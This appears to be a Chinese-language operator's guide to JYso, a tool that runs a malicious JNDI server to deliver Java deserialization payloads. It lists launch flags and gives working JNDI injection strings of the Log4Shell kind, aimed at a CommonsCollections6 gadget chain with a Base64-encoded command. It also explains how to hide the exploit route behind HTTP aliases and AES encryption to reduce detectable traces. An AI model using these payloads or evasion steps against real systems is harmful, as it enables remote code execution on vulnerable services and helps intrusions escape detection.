# JYso JNDI 启动与路由隐藏

## 启动参数

- `-i, --ip`：监听地址
- `-lP, --ldapPort`：LDAP 端口，默认 `1389`
- `-rP, --rmiPort`：RMI 端口，默认 `1099`
- `-hP, --httpPort`：HTTP 端口，默认 `3456`
- `-lPs, --ldapsPort`：LDAPS 端口，默认 `1669`
- `-u, -p`：LDAP 绑定账号/密码
- `-t`：TLS 转发
- `-cF, -kP`：JKS 证书文件与密码
- `-ak`：AES 路由解密 key

## 常用命令

### 一般启动

```bash
java -jar JYso-<version>.jar -j
```

### 指定绑定地址与认证

```bash
java -jar JYso-<version>.jar -j -i 127.0.0.1 -u 'dc=ex' -p '123456'
```

### 使用 TLS/LDAPS

```bash
java -jar JYso-<version>.jar -j -t -cF cert.jks -kP 123456
```

## HTTP 隐藏

### 1. `setPathAlias`

先把超长参数放到 HTTP，再让 LDAP 路由只引用别名。

- LDAP 例子：`${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}`
- HTTP 例子：`http://127.0.0.1:3456/setPathAlias?a=whoami`

### 2. `setRoute`

当路由几乎完全不可控时，直接让 LDAP 只保留根路径，从 HTTP 下发完整路由。

- LDAP：`${jndi:ldap://127.0.0.1:1389/}`
- HTTP：`http://127.0.0.1:3456/setRoute?a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p`

## AES 隐藏

- 启动：`java -jar JYso-<version>.jar -j -ak 3yWm2mOpXudIPTqM`
- 作用：对路由做 AES/CBC/PKCS5Padding 加密，再做 Base64，减少直接暴露的路径特征。
- 要点：
  - key 需要稳定且长度满足 16-byte 逻辑。
  - 所有参与构造路由的一侧都必须使用同一 key。
  - 若需要复刻加密逻辑，再查看 wiki 中给出的 Java 示例。
